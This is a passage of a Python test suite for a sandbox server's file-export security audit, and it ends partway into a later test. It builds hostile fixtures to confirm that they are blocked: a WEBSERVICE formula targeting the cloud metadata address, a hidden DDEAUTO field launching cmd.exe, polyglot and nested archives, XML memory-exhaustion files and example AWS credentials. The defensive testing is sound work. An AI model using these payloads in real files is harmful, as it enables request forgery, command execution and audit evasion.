    name_b = "Northwind Credit Opportunities Fund II LP - Class B"
    name_c = "Northwind Credit Opportunities Fund II LP - Class C"
    ws_a = rep.add_sheet(name_a)
    ws_b = rep.add_sheet(name_b)
    assert rep._ws(name_a) is ws_a
    assert rep._ws(name_b) is ws_b
    rep.add_table(name_a, [{"Item": "A-Only", "Val": 100}])
    rep.add_table(name_b, [{"Item": "B-Only", "Val": 200}])
    rep.add_table(name_c, [{"Item": "C-Only", "Val": 300}])
    assert len(rep.wb.sheetnames) == 3
    assert any(cell.value == "A-Only" for row in ws_a.iter_rows() for cell in row)
    assert not any(cell.value == "B-Only" for row in ws_a.iter_rows() for cell in row)
    assert any(cell.value == "B-Only" for row in ws_b.iter_rows() for cell in row)
    ws_c = rep._ws(name_c)
    assert ws_c is not ws_a and ws_c is not ws_b
    assert any(cell.value == "C-Only" for row in ws_c.iter_rows() for cell in row)

    assert cells.Formula("=SUM(B2#)").expr == "=SUM(_xlfn.ANCHORARRAY(B2))"
    assert cells.Formula("=SUM('Q4 Data'!$B$2#)").expr == "=SUM(_xlfn.ANCHORARRAY('Q4 Data'!$B$2))"
    assert (
        cells.Formula("=LET(x,A1+1,y,x*2,y+3)").expr == "=_xlfn.LET(_xlpm.x,A1+1,_xlpm.y,_xlpm.x*2,_xlpm.y+3)"
    )
    assert (
        cells.Formula("=LET(x,10,LET(y,x+1,x+y))").expr
        == "=_xlfn.LET(_xlpm.x,10,_xlfn.LET(_xlpm.y,_xlpm.x+1,_xlpm.x+_xlpm.y))"
    )
    assert cells.Formula("=_xlfn.LET(_xlpm.x,A1+1,_xlpm.x*2)").expr == "=_xlfn.LET(_xlpm.x,A1+1,_xlpm.x*2)"
    assert cells.Formula("=ISO.CEILING(A1,5)").expr == "=ISO.CEILING(A1,5)"
    assert tokens._normalize_xlfn_formula("=ISO.CEILING(A1,5)") == "=ISO.CEILING(A1,5)"
    assert safety.is_safe_excel_formula("=_xlfn.LET(_xlpm.x,A1+1,_xlpm.y,_xlpm.x*2,_xlpm.y+3)")
    assert not safety.is_safe_excel_formula("=_xlpm.unbound+1")
    assert not safety.is_safe_excel_formula("=SUM(B2##)")
    with pytest.raises(ValueError, match="Unsafe Excel formula"):
        cells.Formula("=SUM(B2##)")

    da_path = tmp_path / "dynamic_arrays.xlsx"
    da_rep = excel_report.ExcelReport("DA")
    da_ws = da_rep.add_sheet("Model")
    da_rep.add_table(
        da_ws,
        [{"Name": "A", "Val": 10, "Filtered": None, "Sorted": None, "LetCalc": None}],
        formulas={
            "Filtered": "=FILTER(B2:B10,B2:B10>0)",
            "Sorted": "=SORT(B2:B10,1,-1)",
            "LetCalc": "=LET(x,B{r}+1,x*2)",
        },
    )
    da_rep.save(str(da_path))
    da_bytes = da_path.read_bytes()
    with zipfile.ZipFile(da_path, "r") as zf:
        names = set(zf.namelist())
        assert "xl/metadata.xml" in names
        assert b"XLDAPR" in zf.read("xl/metadata.xml")
        assert b"sheetMetadata" in zf.read("xl/_rels/workbook.xml.rels")
        assert b"/xl/metadata.xml" in zf.read("[Content_Types].xml")
        s1_xml = zf.read("xl/worksheets/sheet1.xml")
        assert b't="array"' in s1_xml
        assert b'cm="1"' in s1_xml
        assert b"_xlfn._xlws.FILTER" in s1_xml
        assert b"_xlfn._xlws.SORT" in s1_xml
        assert b"_xlfn.LET(_xlpm.x," in s1_xml
    assert archives.audit_ooxml_zip_stream(da_bytes, expect_ooxml=True) is None

    assert column_meaning._is_ratio_format('0.0" x"')
    assert column_meaning._is_ratio_format(r"0.0\ \x")
    assert not column_meaning._is_ratio_format('0.0 "boxes"')


@pytest.mark.asyncio
async def test_v4_real_export_tool_streaming_memory_xlsb_nested_and_word_charts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """End-to-end test driving the REAL `server.create()` `export` tool closure:
    - H-1: 40k x 12 random floats & crafted 40 MB XML stay bounded in memory (streaming iterparse!)
    - M-1: crafted .xlsb (b&#105;nary, UTF-16 CT, renamed xl/wb.bin, application/octet-stream + \\xa0) BLOCKED
    - Lows: nested unsafe workbook in .tar.gz, .tar.gz in .zip, ppt/notes.txt decoy, xl/media/ ALL BLOCKED;
            ordinary ZIP with README.md + readme.md ALLOWED; Word .docx chart + %20 PPTX chart ALLOWED."""
    import contextlib
    import io
    import random
    import tarfile
    import tracemalloc
    import zipfile
    from types import SimpleNamespace

    import pandas as pd
    from mcp.types import TextContent
    from sandbox_mcp import server as srv_mod
    from sandbox_mcp.tools import exporting

    files: dict[str, bytes] = {}
    exported: list[str] = []

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **kw):
            aid = f"art_{len(exported) + 1}"
            exported.append(kw["name"])
            return aid

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    class _Snapshots:
        pass

    mcp_server = srv_mod.create(
        core=_Core(),
        backend=_Backend(),
        store=_Store(),
        artifacts=_Artifacts(),
        snapshots=_Snapshots(),
    )

    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_call = SimpleNamespace(claims=claims, permitted=[])
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    mcp_server._sessions.use = _use
    mcp_server._sessions.taint = _noop_async
    mcp_server._sessions.sync_reads = _noop_async

    export_tool = mcp_server._tool_manager._tools["export"]
    export_fn = export_tool.fn
    for cell in export_fn.__closure__ or ():
        obj = cell.cell_contents
        if hasattr(obj, "check") and obj.__class__.__name__ == "Guard":

            async def _check(_tool):
                return fake_call

            obj.check = _check

    async def _call_export(path: str, name: str | None = None):
        res = await export_fn(path=path, name=name)
        txt = res.content[0].text if res.content and isinstance(res.content[0], TextContent) else ""
        return bool(res.is_error), txt

    clean_p = tmp_path / "clean.xlsx"
    excel_report.write_excel(str(clean_p), {"S1": [{"A": 1, "B": 2}]})
    clean_xlsx = clean_p.read_bytes()

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://169.254.169.254")</f></c></row></sheetData></worksheet>'.encode()
    evil_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(evil_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(
                info, evil_sheet if info.filename == "xl/worksheets/sheet1.xml" else zin.read(info.filename)
            )
    evil_xlsx = evil_buf.getvalue()

    for ct_bytes, label in (
        (
            (
                b'<?xml version="1.0" encoding="UTF-8"?>'
                b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                b'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                b'<Override PartName="/xl/wb.bin" ContentType="application/vnd.ms-excel.sheet.b&#105;nary.macroEnabled.main"/>'
                b"</Types>"
            ),
            "entity_xlsb.xlsb",
        ),
        (
            (
                '<?xml version="1.0" encoding="UTF-16"?>'
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                '<Override PartName="/xl/wb.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/>'
                "</Types>"
            ).encode("utf-16"),
            "utf16_xlsb_noext",
        ),
    ):
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w") as zf:
            zf.writestr("[Content_Types].xml", ct_bytes)
            zf.writestr(
                "_rels/.rels",
                '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/wb.bin"/>'
                "</Relationships>",
            )
            zf.writestr("xl/wb.bin", b"\x83\x00\x01fake-biff12")
        files[label] = xb.getvalue()
        is_err, msg = await _call_export(label)
        assert is_err, f"M-1 bypass exported OK for {label}: {msg}"

    oct_buf = io.BytesIO()
    with zipfile.ZipFile(oct_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/octet-stream"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/workbook.xml",
            f'<workbook xmlns="{ns}"><sheets><sheet name="S1" sheetId="1" r:id="rId1" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/></sheets></workbook>',
        )
        zf.writestr("xl/worksheets/sheet1.xml", b"\xa0" + evil_sheet)
    files["octet.xlsx"] = oct_buf.getvalue()
    is_err, msg = await _call_export("octet.xlsx")
    assert is_err, f"M-1 octet-stream + \\xa0 exported OK: {msg}"

    clean_tg = io.BytesIO()
    with tarfile.open(fileobj=clean_tg, mode="w:gz") as tf:
        ti = tarfile.TarInfo("Model.xlsx")
        ti.size = len(clean_xlsx)
        tf.addfile(ti, io.BytesIO(clean_xlsx))
    files["clean_bundle.tar.gz"] = clean_tg.getvalue()
    is_err, msg = await _call_export("clean_bundle.tar.gz")
    assert not is_err, f"clean .tar.gz blocked: {msg}"

    tg_buf = io.BytesIO()
    with tarfile.open(fileobj=tg_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("Model.xlsx")
        ti.size = len(evil_xlsx)
        tf.addfile(ti, io.BytesIO(evil_xlsx))
    files["bundle.tar.gz"] = tg_buf.getvalue()
    is_err, msg = await _call_export("bundle.tar.gz")
    assert is_err and "WEBSERVICE" in msg, f"evil .tar.gz bypassed: {msg}"

    z_tg = io.BytesIO()
    with zipfile.ZipFile(z_tg, "w") as zf:
        zf.writestr("nested.tar.gz", tg_buf.getvalue())
    files["outer.zip"] = z_tg.getvalue()
    is_err, msg = await _call_export("outer.zip")
    assert is_err and "WEBSERVICE" in msg, f".tar.gz inside .zip bypassed: {msg}"

    decoy_z = io.BytesIO()
    with zipfile.ZipFile(decoy_z, "w") as zf:
        zf.writestr("ppt/notes.txt", "decoy")
        zf.writestr("Model.xlsx", evil_xlsx)
    files["decoy.zip"] = decoy_z.getvalue()
    is_err, msg = await _call_export("decoy.zip")
    assert is_err and "WEBSERVICE" in msg, f"ppt/notes.txt decoy bypassed: {msg}"

    media_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(media_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(info, zin.read(info.filename))
        zout.writestr("xl/media/hidden.xlsx", evil_xlsx)
    files["media_hidden.xlsx"] = media_buf.getvalue()
    is_err, msg = await _call_export("media_hidden.xlsx")
    assert is_err and "WEBSERVICE" in msg, f"xl/media/ hidden workbook bypassed: {msg}"

    ord_z = io.BytesIO()
    with zipfile.ZipFile(ord_z, "w") as zf:
        zf.writestr("README.md", "upper")
        zf.writestr("readme.md", "lower")
    files["docs.zip"] = ord_z.getvalue()
    is_err, msg = await _call_export("docs.zip")
    assert not is_err, f"ordinary ZIP with README.md + readme.md blocked: {msg}"

    docx_buf = io.BytesIO()
    with zipfile.ZipFile(docx_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr(
            "word/document.xml",
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>',
        )
        zf.writestr(
            "word/charts/_rels/chart1.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" Target="../embeddings/Chart%20Data.xlsx"/>'
            "</Relationships>",
        )
        zf.writestr("word/embeddings/Chart Data.xlsx", clean_xlsx)
    files["report.docx"] = docx_buf.getvalue()
    is_err, msg = await _call_export("report.docx")
    assert not is_err, f"clean Word chart .docx blocked: {msg}"

    row_chunk = '<row r="1"><c r="A1"><v>123.45</v></c><c r="B1"><v>678.90</v></c></row>'
    big_xml = (
        f'<worksheet xmlns="{ns}"><sheetData>' + (row_chunk * 260_000) + "</sheetData></worksheet>"
    ).encode()
    assert len(big_xml) > 18_000_000
    big_z = io.BytesIO()
    with zipfile.ZipFile(big_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("xl/worksheets/sheet1.xml", big_xml)
    files["crafted_20mb.xlsx"] = big_z.getvalue()
    del big_xml

    is_err, msg = await _call_export("crafted_20mb.xlsx")
    assert not is_err, f"clean 20 MB XML workbook blocked: {msg}"
    with monkeypatch.context() as m:
        m.setattr(exporting, "_EXPORT_AUDIT_TIMEOUT_SECONDS", 240.0)
        tracemalloc.start()
        try:
            is_err, msg = await _call_export("crafted_20mb.xlsx")
            _cur, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()
    assert not is_err, f"clean 20 MB XML workbook blocked while traced: {msg}"
    assert peak < 50_000_000, f"streaming audit memory too high: {peak / 1_000_000:.1f} MB"

    rng = random.Random(7)
    big_df = pd.DataFrame({f"C{i}": [rng.random() for _ in range(18_000)] for i in range(12)})
    p18 = tmp_path / "rand18k_export.xlsx"
    excel_report.write_excel(str(p18), {"Data": big_df})
    files["rand18k.xlsx"] = p18.read_bytes()
    is_err, msg = await _call_export("rand18k.xlsx")
    assert not is_err, f"18k x 12 random float export blocked: {msg}"


@pytest.mark.asyncio
async def test_v5_audit_polyglots_oom_xlsb_v7tar_docprops_and_streaming(tmp_path: Path) -> None:
    """Opus 5.6 v5 regressions through real `server.create()` `export` tool:
    - H-1: tar+ZIP, gzip+ZIP, gzip(tar+ZIP), nested polyglots (creds & WEBSERVICE) ALL BLOCKED
    - H-2: crafted XML OOM vectors (unknown names, nested <f> children, .rels junk, CT junk, repeated bad formulas,
           excessive definedNames) ALL BLOCKED in O(1) RAM
    - H-3: binary .xlsb exports refused outright (with .xlsx guidance)
    - M-1: old-style v7 tar (top-level, renamed, nested in ZIP) audited; corrupt .tar rejected; clean v7 tar allowed
    - M-2: Word DDE field hidden under docProps/d.xml BLOCKED
    - M-3: concurrent large .csv.gz / .tar.gz exports stream in O(1) RAM; secrets inside caught
    - L-1..L-4: LET braces + Unicode, renamed ws.title keeps cm='1', missing rel / %31 / 1k leading spaces, UTF-32-LE BOM."""
    import asyncio
    import contextlib
    import gzip
    import io
    import tarfile
    import tracemalloc
    import zipfile
    from types import SimpleNamespace

    from mcp.types import TextContent
    from sandbox_mcp import server as srv_mod
    from sandbox_mcp.office.formulas import safety

    assert (
        cells.Formula("=LET(x,{1,2},y,3,SUM(x)+y)").expr
        == "=_xlfn.LET(_xlpm.x,{1,2},_xlpm.y,3,SUM(_xlpm.x)+_xlpm.y)"
    )
    assert cells.Formula("=LET(é,1,é+2)").expr == "=_xlfn.LET(_xlpm.é,1,_xlpm.é+2)"
    assert safety.is_safe_excel_formula("=_xlfn.LET(_xlpm.x,{1,2},_xlpm.y,3,SUM(_xlpm.x)+_xlpm.y)")

    ren_path = tmp_path / "renamed_da.xlsx"
    ren_rep = excel_report.ExcelReport("Ren")
    ren_ws = ren_rep.add_sheet("Draft")
    ren_rep.add_table(
        ren_ws,
        [{"Name": "A", "Val": 10, "Filtered": None}],
        formulas={"Filtered": "=FILTER(B2:B10,B2:B10>0)"},
    )
    ren_ws.title = "Final Model"
    ren_rep.save(str(ren_path))
    with zipfile.ZipFile(ren_path, "r") as zf:
        assert "xl/metadata.xml" in zf.namelist()
        assert b'cm="1"' in zf.read("xl/worksheets/sheet1.xml")

    files: dict[str, bytes] = {}
    exported: list[str] = []

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **kw):
            aid = f"art_{len(exported) + 1}"
            exported.append(kw["name"])
            return aid

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    class _Snapshots:
        pass

    mcp_server = srv_mod.create(
        core=_Core(),
        backend=_Backend(),
        store=_Store(),
        artifacts=_Artifacts(),
        snapshots=_Snapshots(),
    )
    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_call = SimpleNamespace(claims=claims, permitted=[])
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    mcp_server._sessions.use = _use
    mcp_server._sessions.taint = _noop_async
    mcp_server._sessions.sync_reads = _noop_async
    export_fn = mcp_server._tool_manager._tools["export"].fn
    for cell in export_fn.__closure__ or ():
        obj = cell.cell_contents
        if hasattr(obj, "check") and obj.__class__.__name__ == "Guard":

            async def _check(_tool):
                return fake_call

            obj.check = _check

    async def _call_export(path: str, name: str | None = None):
        res = await export_fn(path=path, name=name)
        txt = res.content[0].text if res.content and isinstance(res.content[0], TextContent) else ""
        return bool(res.is_error), txt

    clean_p = tmp_path / "clean_v5.xlsx"
    excel_report.write_excel(str(clean_p), {"S1": [{"A": 1, "B": 2}]})
    clean_xlsx = clean_p.read_bytes()

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://169.254.169.254")</f></c></row></sheetData></worksheet>'.encode()
    evil_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(evil_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(
                info, evil_sheet if info.filename == "xl/worksheets/sheet1.xml" else zin.read(info.filename)
            )
    evil_xlsx = evil_buf.getvalue()

    cred_zip_buf = io.BytesIO()
    with zipfile.ZipFile(cred_zip_buf, "w") as zf:
        zf.writestr("secret.txt", "AWS_KEY=AKIAIOSFODNN7EXAMPLE\n")
    cred_zip = cred_zip_buf.getvalue()

    small_tar_buf = io.BytesIO()
    with tarfile.open(fileobj=small_tar_buf, mode="w:") as tf:
        ti = tarfile.TarInfo("ok.txt")
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    small_tar = small_tar_buf.getvalue()
    small_gz = gzip.compress(b"hello world")

    poly_cases = {
        "tar_cred.tar": small_tar + cred_zip,
        "gz_cred.gz": small_gz + cred_zip,
        "tar_evil.zip": small_tar + evil_xlsx,
        "gz_evil.gz": small_gz + evil_xlsx,
        "gz_inner_tar_evil.tar.gz": gzip.compress(small_tar + evil_xlsx),
    }
    nested_poly_z = io.BytesIO()
    with zipfile.ZipFile(nested_poly_z, "w") as zf:
        zf.writestr("inner.gz", small_gz + evil_xlsx)
    poly_cases["nested_poly.zip"] = nested_poly_z.getvalue()
    for fname, payload in poly_cases.items():
        files[fname] = payload
        is_err, msg = await _call_export(fname)
        assert is_err, f"H-1 polyglot {fname} exported OK: {msg}"

    oom_cases: dict[str, bytes] = {}
    for label, part_name, body in (
        (
            "oom_unknown_names.xlsx",
            "xl/worksheets/sheet1.xml",
            (
                f'<worksheet xmlns="{ns}"><sheetData>'
                + "".join(f'<row r="{i}"><c r="A{i}"><f>zzzz{i}</f></c></row>' for i in range(1, 50_000))
                + "</sheetData></worksheet>"
            ).encode(),
        ),
        (
            "oom_nested_f_children.xlsx",
            "xl/worksheets/sheet1.xml",
            (
                f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>'
                + ("<x/>" * 50_000)
                + "</f></c></row></sheetData></worksheet>"
            ).encode(),
        ),
        (
            "oom_bad_formulas.xlsx",
            "xl/worksheets/sheet1.xml",
            (
                f'<worksheet xmlns="{ns}"><sheetData>'
                + ('<row r="1"><c r="A1"><f>@</f></c></row>' * 50_000)
                + "</sheetData></worksheet>"
            ).encode(),
        ),
        (
            "oom_ct_junk.xlsx",
            "[Content_Types].xml",
            (
                b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                + (b"<j/>" * 700_000)
                + b"</Types>"
            ),
        ),
        (
            "oom_rels_junk.xlsx",
            "_rels/.rels",
            (
                b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                + (b"<j/>" * 700_000)
                + b"</Relationships>"
            ),
        ),
    ):
        zb = io.BytesIO()
        with zipfile.ZipFile(zb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            if part_name != "[Content_Types].xml":
                zf.writestr(
                    "[Content_Types].xml",
                    '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
                )
            zf.writestr(part_name, body)
        oom_cases[label] = zb.getvalue()
        del body
    for fname, payload in oom_cases.items():
        files[fname] = payload
        tracemalloc.start()
        is_err, msg = await _call_export(fname)
        _cur, peak = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        assert is_err, f"H-2 crafted {fname} exported OK: {msg}"
        assert peak < 50_000_000, f"H-2 {fname} heap too high: {peak / 1_000_000:.1f} MB"

    xlsb_buf = io.BytesIO()
    with zipfile.ZipFile(xlsb_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Override PartName="/xl/workbook.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/>'
            "</Types>",
        )
        zf.writestr("xl/workbook.bin", b"\x83\x00\x01biff12")
    for fname in ("Model.xlsb", "Model_disguised.xlsx", "Model_noext"):
        files[fname] = xlsb_buf.getvalue()
        is_err, msg = await _call_export(fname)
        assert is_err and ".xlsx" in msg, f"H-3 {fname} not refused with .xlsx guidance: {msg}"

    def _make_v7_tar(entries: list[tuple[str, bytes]]) -> bytes:
        chunks: list[bytes] = []
        for ename, edata in entries:
            hdr = bytearray(512)
            hdr[0 : len(ename)] = ename.encode("ascii")
            hdr[100:108] = b"0000644\x00"
            hdr[108:116] = b"0000000\x00"
            hdr[116:124] = b"0000000\x00"
            hdr[124:136] = f"{len(edata):011o}\x00".encode("ascii")
            hdr[136:148] = b"00000000000\x00"
            hdr[148:156] = b"        "
            hdr[156:157] = b"0"
            chk = sum(hdr)
            hdr[148:156] = f"{chk:06o}\x00 ".encode("ascii")
            chunks.append(bytes(hdr))
            chunks.append(edata)
            rem = len(edata) % 512
            if rem:
                chunks.append(b"\x00" * (512 - rem))
        chunks.append(b"\x00" * 1024)
        return b"".join(chunks)

    v7_evil = _make_v7_tar([("evil.xlsx", evil_xlsx), ("pad.bin", b"A" * 70_000)])
    assert v7_evil[257:262] != b"ustar"
    files["v7_evil.tar"] = v7_evil
    files["v7_evil.bin"] = v7_evil
    v7_in_zip = io.BytesIO()
    with zipfile.ZipFile(v7_in_zip, "w") as zf:
        zf.writestr("payload.dat", v7_evil)
    files["v7_in_zip.zip"] = v7_in_zip.getvalue()
    for fname in ("v7_evil.tar", "v7_evil.bin", "v7_in_zip.zip"):
        is_err, msg = await _call_export(fname)
        assert is_err and "WEBSERVICE" in msg, f"M-1 v7 tar {fname} bypassed: {msg}"

    v7_clean = _make_v7_tar([("clean.xlsx", clean_xlsx)])
    assert v7_clean[257:262] != b"ustar"
    files["v7_clean.tar"] = v7_clean
    is_err, msg = await _call_export("v7_clean.tar")
    assert not is_err, f"clean v7 tar blocked: {msg}"

    files["corrupt.tar"] = b"definitely not a tar archive"
    is_err, msg = await _call_export("corrupt.tar")
    assert is_err, f"corrupt .tar exported OK: {msg}"

    wns = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
    dde_docx = io.BytesIO()
    with zipfile.ZipFile(dde_docx, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("word/document.xml", f'<w:document xmlns:w="{wns}"><w:body><w:p/></w:body></w:document>')
        zf.writestr(
            "docProps/d.xml",
            f'<w:p xmlns:w="{wns}"><w:fldSimple w:instr="DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe /c calc"/></w:p>',
        )
    files["docprops_dde.docx"] = dde_docx.getvalue()
    is_err, msg = await _call_export("docprops_dde.docx")
    assert is_err, f"M-2 docProps Word DDE exported OK: {msg}"

    csv_line = b"2026-01-01,ItemA,123.45,USD,note\n"
    csv_gz_clean = gzip.compress(csv_line * 600_000)
    files["big1.csv.gz"] = csv_gz_clean
    files["big2.csv.gz"] = csv_gz_clean
    tracemalloc.start()
    r1, r2 = await asyncio.gather(_call_export("big1.csv.gz"), _call_export("big2.csv.gz"))
    _cur, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    assert not r1[0] and not r2[0], f"M-3 concurrent clean .csv.gz failed: {r1}, {r2}"
    assert peak < 40_000_000, f"M-3 streaming .csv.gz heap too high: {peak / 1_000_000:.1f} MB"

    csv_gz_secret = gzip.compress((csv_line * 100_000) + b"AKIAIOSFODNN7EXAMPLE\n" + (csv_line * 100_000))
    files["secret.csv.gz"] = csv_gz_secret
    is_err, msg = await _call_export("secret.csv.gz")
    assert is_err and "credential" in msg.lower(), f"M-3 secret inside .csv.gz missed: {msg}"

    miss_rel = io.BytesIO()
    with zipfile.ZipFile(miss_rel, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/missing.xml"/>'
            "</Relationships>",
        )
        zf.writestr("xl/workbook.xml", f'<workbook xmlns="{ns}"/>')
    files["missing_rel.xlsx"] = miss_rel.getvalue()
    is_err, msg = await _call_export("missing_rel.xlsx")
    assert is_err, f"L-3 missing rel target exported OK: {msg}"

    ws_spaces = io.BytesIO()
    with zipfile.ZipFile(ws_spaces, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("xl/workbook.xml", f'<workbook xmlns="{ns}"/>')
        zf.writestr("xl/s%31.dat", (b" " * 1_000) + evil_sheet)
    files["spaces_s31.xlsx"] = ws_spaces.getvalue()
    is_err, msg = await _call_export("spaces_s31.xlsx")
    assert is_err and "WEBSERVICE" in msg, f"L-3 1k-space s%31.dat bypassed: {msg}"

    utf32_secret = b"\xff\xfe\x00\x00" + "AWS_KEY=AKIAIOSFODNN7EXAMPLE\n".encode("utf-32-le")
    files["utf32.txt"] = utf32_secret
    files["utf32.txt.gz"] = gzip.compress(utf32_secret)
    u32_z = io.BytesIO()
    with zipfile.ZipFile(u32_z, "w") as zf:
        zf.writestr("note.txt", utf32_secret)
    files["utf32.zip"] = u32_z.getvalue()
    for fname in ("utf32.txt", "utf32.txt.gz", "utf32.zip"):
        is_err, msg = await _call_export(fname)
        assert is_err and "credential" in msg.lower(), f"L-4 UTF-32-LE BOM secret {fname} missed: {msg}"


@pytest.mark.asyncio
async def test_v6_audit_tar_metadata_xml_oom_speed_cancel_nested_and_lows(tmp_path: Path) -> None:
    """Opus 5.6 v6 regressions through real `server.create()` `export` tool:
    - H-1: credentials & ZIP/WEBSERVICE hidden in tar PAX comment, uname, unknown-type (`Z`) member, GNU longname,
           and member padding (top-level `.tar`, `.tar.gz`, and inside `.zip`) ALL BLOCKED
    - H-2: 1M attributes on one tag, 1M `<!ENTITY>` DTD, and 20k empty `<instrText/>` in one Word field ALL BLOCKED fast in O(1) RAM
    - M-1: 4,999 defined names + 50,000 formulas finishes in <3s (pre-lowercased name set)
    - M-2: cancelling an export keeps `export_audit_sem` held until the worker thread exits AND signals cancel_event
    - M-3: nested `gz(tar(tar(25 MB CSV)))` exports in O(1) RAM
    - L-1..L-4: `0o`/base-256 tar checksum, `<a/>` + evil xlsx at `xl/media/x.dat`, `cp037` `.xml.gz` entity key,
                `.ods` `WEBSERVICE` blocked / clean `.ods` allowed / legacy `.xls` blocked."""
    import asyncio
    import contextlib
    import gzip
    import io
    import tarfile
    import time
    import tracemalloc
    import zipfile
    from types import SimpleNamespace

